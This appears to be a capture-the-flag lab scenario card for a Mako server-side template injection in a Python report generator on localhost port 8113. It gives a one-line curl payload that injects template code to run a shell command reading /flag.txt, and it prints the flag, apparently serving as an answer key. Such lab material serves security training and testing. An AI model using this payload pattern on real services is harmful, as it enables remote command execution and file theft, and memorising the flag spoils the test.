# Scenario 113 — Mako SSTI in Python report generator

**Port:** 8113 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** SSTI-MAKO

`curl --data-urlencode 't=<% import os; x=os.popen("cat /flag.txt").read() %>${x}' -G http://localhost:8113/report`

## Flag
`FLAG{05237803d685cb26bd6518f2fb194a12}`
